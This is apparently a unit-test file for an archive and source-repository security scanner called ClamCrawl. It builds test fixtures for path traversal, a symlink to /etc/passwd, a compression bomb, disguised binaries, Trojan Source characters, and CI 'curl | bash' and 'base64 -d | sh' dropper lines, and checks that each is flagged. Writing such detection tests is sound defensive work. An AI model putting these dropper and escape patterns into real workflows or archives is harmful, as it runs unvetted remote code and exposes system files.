"""Unit & security regression tests for ClamCrawl v0.1.1 profiles and parallel scanning."""
import io
import json
import os
import shutil
import struct
import subprocess
import tarfile
import tempfile
import unittest
import zipfile

from clamcrawl.cli import main as cli_main
from clamcrawl.inspectors_toolchain import scan_path_profiled
from clamcrawl.model_inspect import inspect_model_file


def _make_elf(e_machine: int) -> bytes:
    """Build a minimal 64-byte valid little-endian 64-bit ELF header for e_machine."""
    hdr = bytearray(64)
    hdr[0:4] = b"\x7fELF"
    hdr[4] = 2  # 64-bit
    hdr[5] = 1  # little-endian
    hdr[6] = 1  # ELF version
    struct.pack_into("<H", hdr, 16, 3)          # ET_DYN
    struct.pack_into("<H", hdr, 18, e_machine)  # 183=aarch64, 62=x86_64
    struct.pack_into("<I", hdr, 20, 1)
    return bytes(hdr)


def _add_tar_bytes(tf: tarfile.TarFile, name: str, data: bytes) -> None:
    ti = tarfile.TarInfo(name=name)
    ti.size = len(data)
    tf.addfile(ti, io.BytesIO(data))


class TestClamCrawlV011Profiles(unittest.TestCase):
    def test_2500_member_tar_fails_checkpoint_passes_toolchain(self):
        with tempfile.TemporaryDirectory() as td:
            fp = os.path.join(td, "sdk_2500.tar")
            with tarfile.open(fp, "w") as tf:
                for i in range(2500):
                    _add_tar_bytes(tf, f"sdk/src/f{i:04d}.lean", b"def x := 1\n")

            # Default checkpoint profile MUST still fail on > 2,000 members
            r_ckpt = inspect_model_file(fp)
            self.assertEqual(r_ckpt["verdict"], "FAIL")
            self.assertEqual(r_ckpt["fails"][0]["rule"], "TAR_MEMBER_BOMB")

            # Explicit --profile toolchain MUST pass with 2,500 clean members
            r_tc = scan_path_profiled(
                fp,
                profile_name="toolchain",
                backend="builtin",
                procs=4,
                allow_builtin_pass=True,
            )
            self.assertEqual(r_tc["final_verdict"], "PASS")
            self.assertEqual(r_tc["members_scanned"], 2500)
            self.assertEqual(r_tc["counts"]["PASS"], 2500)

    def test_traversal_and_symlink_escape_hard_fail_under_toolchain_and_source_repo(self):
        with tempfile.TemporaryDirectory() as td:
            # 1. Parent traversal
            f_trav = os.path.join(td, "trav.tar")
            with tarfile.open(f_trav, "w") as tf:
                _add_tar_bytes(tf, "../evil.sh", b"echo hi\n")
            for prof in ("toolchain", "source-repo"):
                res = scan_path_profiled(f_trav, profile_name=prof, backend="builtin", allow_builtin_pass=True)
                self.assertEqual(res["final_verdict"], "FAIL")
                self.assertTrue(any(f["rule"] == "ARCHIVE_PATH_TRAVERSAL" for f in res["fails"]))

            # 2. Symlink escape outside archive root
            f_sym_bad = os.path.join(td, "sym_escape.tar")
            with tarfile.open(f_sym_bad, "w") as tf:
                ti = tarfile.TarInfo(name="sdk/lib/escape.so")
                ti.type = tarfile.SYMTYPE
                ti.linkname = "../../../etc/passwd"
                tf.addfile(ti)
            res_bad = scan_path_profiled(f_sym_bad, profile_name="toolchain", backend="builtin", allow_builtin_pass=True)
            self.assertEqual(res_bad["final_verdict"], "FAIL")
            self.assertTrue(any(f["rule"] == "ARCHIVE_SYMLINK_ESCAPE" for f in res_bad["fails"]))

            # 3. Legitimate internal relative symlink (lib/libfoo.so -> libfoo.so.1) MUST PASS
            f_sym_ok = os.path.join(td, "sym_ok.tar")
            with tarfile.open(f_sym_ok, "w") as tf:
                _add_tar_bytes(tf, "sdk/lib/libfoo.so.1", _make_elf(183))
                ti = tarfile.TarInfo(name="sdk/lib/libfoo.so")
                ti.type = tarfile.SYMTYPE
                ti.linkname = "libfoo.so.1"
                tf.addfile(ti)
            res_ok = scan_path_profiled(
                f_sym_ok,
                profile_name="toolchain",
                expected_arch="aarch64",
                backend="builtin",
                allow_builtin_pass=True,
            )
            self.assertEqual(res_ok["final_verdict"], "PASS")
            self.assertEqual(res_ok["symlinks_checked"], 1)

    def test_200_to_1_compression_bomb_hard_fails_under_toolchain_and_source_repo(self):
        with tempfile.TemporaryDirectory() as td:
            fp = os.path.join(td, "bomb.tar.gz")
            # 4 MiB of zeros compresses to ~4 KiB (> 800:1 ratio, far above 100:1 cap)
            with tarfile.open(fp, "w:gz") as tf:
                _add_tar_bytes(tf, "sdk/zero.txt", b"0" * (4 * 1024 * 1024))
            for prof in ("toolchain", "source-repo"):
                res = scan_path_profiled(fp, profile_name=prof, backend="builtin", allow_builtin_pass=True)
                self.assertEqual(res["final_verdict"], "FAIL")
                self.assertTrue(any(f["rule"] == "ARCHIVE_COMPRESSION_BOMB" for f in res["fails"]))

    def test_elf_expected_arch_enforced_and_static_ar_validated(self):
        with tempfile.TemporaryDirectory() as td:
            # Clean aarch64 ELF + valid static archive + valid olean -> PASS
            fp_ok = os.path.join(td, "aarch64_ok.tar")
            with tarfile.open(fp_ok, "w") as tf:
                _add_tar_bytes(tf, "sdk/bin/tool", _make_elf(183))
                _add_tar_bytes(tf, "sdk/lib/libfoo.a", b"!<arch>\n" + b"A" * 64)
                _add_tar_bytes(tf, "sdk/lib/Mod.olean", b"olean\x02\x014.31.0\x00" + b"\x00" * 32)
                _add_tar_bytes(tf, "sdk/lib/Mod.olean.private", b"olean\x02\x014.31.0\x00" + b"\x00" * 32)
                _add_tar_bytes(tf, "sdk/lib/Mod.ir", b"olean\x02\x014.31.0\x00" + b"\x00" * 32)
                _add_tar_bytes(tf, "sdk/bin/wrap", b"#!/usr/bin/env bash\necho ok\n")
            r_ok = scan_path_profiled(
                fp_ok,
                profile_name="toolchain",
                expected_arch="aarch64",
                backend="builtin",
                allow_builtin_pass=True,
            )
            self.assertEqual(r_ok["final_verdict"], "PASS")
            self.assertEqual(r_ok["arch_histogram"].get("aarch64"), 1)

            # Sneak an x86_64 ELF into an --expected-arch aarch64 archive -> FAIL!
            fp_bad = os.path.join(td, "arch_mismatch.tar")
            with tarfile.open(fp_bad, "w") as tf:
                _add_tar_bytes(tf, "sdk/bin/tool", _make_elf(183))
                _add_tar_bytes(tf, "sdk/bin/rogue", _make_elf(62))
            r_bad = scan_path_profiled(
                fp_bad,
                profile_name="toolchain",
                expected_arch="aarch64",
                backend="builtin",
                allow_builtin_pass=True,
            )
            self.assertEqual(r_bad["final_verdict"], "FAIL")
            self.assertTrue(any(f["rule"] == "ARCH_MISMATCH_BINARY" for f in r_bad["fails"]))

    def test_fake_olean_and_fake_static_archive_hard_fail(self):
        with tempfile.TemporaryDirectory() as td:
            fp = os.path.join(td, "fake_olean.tar")
            with tarfile.open(fp, "w") as tf:
                _add_tar_bytes(tf, "sdk/lib/Fake.olean", b"#!/bin/sh\necho disguised\n")
                _add_tar_bytes(tf, "sdk/lib/libfake.a", b"#!/bin/sh\necho disguised\n")
            res = scan_path_profiled(fp, profile_name="toolchain", backend="builtin", allow_builtin_pass=True)
            self.assertEqual(res["final_verdict"], "FAIL")
            rules = {f["rule"] for f in res["fails"]}
            self.assertIn("OLEAN_MAGIC_MISMATCH", rules)
            self.assertIn("BINARY_MAGIC_MISMATCH", rules)

    def test_trojan_source_nul_polyglot_and_ci_droppers_hard_fail_in_source_repo(self):
        with tempfile.TemporaryDirectory() as td:
            # Clean source file + Citation File Format (.cff) metadata
            with open(os.path.join(td, "Good.lean"), "w", encoding="utf-8") as fh:
                fh.write("theorem ok : True := trivial\n")
            with open(os.path.join(td, "CITATION.cff"), "w", encoding="utf-8") as fh:
                fh.write("cff-version: 1.2.0\ntitle: Example\n")
            r_clean = scan_path_profiled(td, profile_name="source-repo", backend="builtin", procs=2, allow_builtin_pass=True)
            self.assertEqual(r_clean["final_verdict"], "PASS")
            self.assertEqual(r_clean["members_scanned"], 2)

            # Trojan Source U+202E in .lean file
            bad_bidi = os.path.join(td, "Trojan.lean")
            with open(bad_bidi, "w", encoding="utf-8") as fh:
                fh.write("-- comment \u202e hidden\ndef x := 1\n")
            r_bidi = scan_path_profiled(bad_bidi, profile_name="source-repo", backend="builtin", allow_builtin_pass=True)
            self.assertEqual(r_bidi["final_verdict"], "FAIL")
            self.assertTrue(any(f["rule"] == "TROJAN_SOURCE_BIDI_UNICODE" for f in r_bidi["fails"]))

            # NUL-byte polyglot in .c file
            bad_nul = os.path.join(td, "poly.c")
            with open(bad_nul, "wb") as fh:
                fh.write(b"int main(){return 0;}\x00\x7fELF")
            r_nul = scan_path_profiled(bad_nul, profile_name="source-repo", backend="builtin", allow_builtin_pass=True)
            self.assertEqual(r_nul["final_verdict"], "FAIL")
            self.assertTrue(any(f["rule"] == "TEXT_NUL_POLYGLOT" for f in r_nul["fails"]))

            # GitHub workflow curl | bash dropper
            wf = os.path.join(td, "ci.yml")
            with open(wf, "w", encoding="utf-8") as fh:
                fh.write("steps:\n  - run: curl -sSf https://example.invalid/install.sh | bash\n")
            r_wf = scan_path_profiled(wf, profile_name="source-repo", backend="builtin", allow_builtin_pass=True)
            self.assertEqual(r_wf["final_verdict"], "FAIL")
            self.assertTrue(any(f["rule"] == "CURL_PIPE_SH_DROPPER" for f in r_wf["fails"]))

            # base64 -d | sh dropper
            b64 = os.path.join(td, "drop.sh")
            with open(b64, "w", encoding="utf-8") as fh:
                fh.write("#!/bin/sh\necho ZWNobyBoYWNr | base64 -d | sh\n")
            r_b64 = scan_path_profiled(b64, profile_name="source-repo", backend="builtin", allow_builtin_pass=True)
            self.assertEqual(r_b64["final_verdict"], "FAIL")
            self.assertTrue(any(f["rule"] == "BASE64_PIPE_SH_DROPPER" for f in r_b64["fails"]))

    def test_unexpected_binary_in_source_repo_fails_closed_as_review_needed(self):
        with tempfile.TemporaryDirectory() as td:
            with open(os.path.join(td, "sneaky_bin"), "wb") as fh:
                fh.write(_make_elf(62))
            res = scan_path_profiled(td, profile_name="source-repo", backend="builtin", allow_builtin_pass=True)
            self.assertEqual(res["final_verdict"], "REVIEW_NEEDED")
            self.assertTrue(any(r["rule"] == "UNEXPECTED_BINARY_IN_SOURCE_REPO" for r in res["reviews"]))

    def test_tar_zst_streaming_and_cli_integration(self):
        if not shutil.which("zstd"):
            self.skipTest("zstd binary not installed")
        with tempfile.TemporaryDirectory() as td:
            tar_fp = os.path.join(td, "mini_sdk.tar")
            zst_fp = os.path.join(td, "mini_sdk.tar.zst")
            out_fp = os.path.join(td, "report.json")
            with tarfile.open(tar_fp, "w") as tf:
                _add_tar_bytes(tf, "mini/bin/app", _make_elf(183))
                _add_tar_bytes(tf, "mini/lib/A.olean", b"olean\x02\x01test\x00" + b"\x00" * 16)
                _add_tar_bytes(tf, "mini/src/A.lean", b"def a := 42\n")
            subprocess.run(["zstd", "-q", tar_fp, "-o", zst_fp], check=True)

            rc = cli_main([
                "scan", zst_fp,
                "--profile", "toolchain",
                "--expected-arch", "aarch64",
                "--backend", "builtin",
                "--allow-builtin-pass",
                "--procs", "4",
                "--quiet",
                "--out", out_fp,
            ])
            self.assertEqual(rc, 0)
            with open(out_fp, encoding="utf-8") as fh:
                rep = json.load(fh)
            self.assertEqual(rep["profile"], "toolchain")
            self.assertEqual(rep["expected_arch"], "aarch64")
            self.assertEqual(rep["final_verdict"], "PASS")
            self.assertEqual(rep["profiled_scan"]["scan_mode"], "tar_zst")
            self.assertEqual(rep["profiled_scan"]["members_scanned"], 3)

    def test_large_member_overlapping_chunk_scan_catches_seam_payload(self):
        """Ensure oversized members split across av_chunk_bytes still catch payloads straddling chunk seams."""
        seen_chunks = []

        def _mock_av(buf: bytes) -> tuple[str, str]:
            seen_chunks.append(len(buf))
            if b"SPLIT_SIG_MARKER" in buf:
                return "INFECTED", "Mock.Split.Sig FOUND"
            return "CLEAN", "OK"

        with tempfile.TemporaryDirectory() as td:
            fp = os.path.join(td, "big_archive.tar")
            # 3 MiB static archive with payload straddling the 1 MiB chunk boundary
            payload = bytearray(b"!<arch>\n" + b"X" * (3 * 1024 * 1024 - 8))
            seam = 1024 * 1024 - 6
            payload[seam : seam + 16] = b"SPLIT_SIG_MARKER"
            with tarfile.open(fp, "w") as tf:
                _add_tar_bytes(tf, "sdk/lib/libbig.a", bytes(payload))

            res = scan_path_profiled(
                fp,
                profile_name="toolchain",
                window_bytes=1024 * 1024,
                overlap_bytes=64 * 1024,
                custom_scanner=_mock_av,
            )
            self.assertEqual(res["final_verdict"], "FAIL")
            self.assertGreaterEqual(len(seen_chunks), 3)
            self.assertTrue(any(f["rule"] == "CLAMAV_SIGNATURE" for f in res["fails"]))

    def test_clamscan_multi_member_archive_guard_fails_fast(self):
        """Scanning > 50 archive members via one-shot clamscan must fail fast recommending clamd."""
        from unittest import mock
        from clamcrawl.inspectors_toolchain import ClamscanMultiMemberGuardError

        with tempfile.TemporaryDirectory() as td:
            fp = os.path.join(td, "sixty.tar")
            with tarfile.open(fp, "w") as tf:
                for i in range(60):
                    _add_tar_bytes(tf, f"pkg/f{i:03d}.lean", b"def x := 1\n")

            with mock.patch("clamcrawl.inspectors_toolchain.resolve_backend", return_value=("clamscan", "/usr/bin/clamscan")):
                with mock.patch("clamcrawl.inspectors_toolchain.scan_bytes_backend", return_value=("CLEAN", "OK")):
                    with self.assertRaises(ClamscanMultiMemberGuardError) as cm:
                        scan_path_profiled(fp, profile_name="toolchain", backend="clamscan")
            self.assertIn("--backend clamd", str(cm.exception))

    def test_clamd_socket_cli_flag_reports_missing_socket_cleanly(self):
        rc = cli_main([
            "scan", "/nonexistent_for_sock_test.tar",
            "--profile", "toolchain",
            "--backend", "clamd",
            "--clamd-socket", "/tmp/does_not_exist_clamd_122426.ctl",
            "--quiet",
        ])
        self.assertEqual(rc, 3)


if __name__ == "__main__":
    unittest.main()
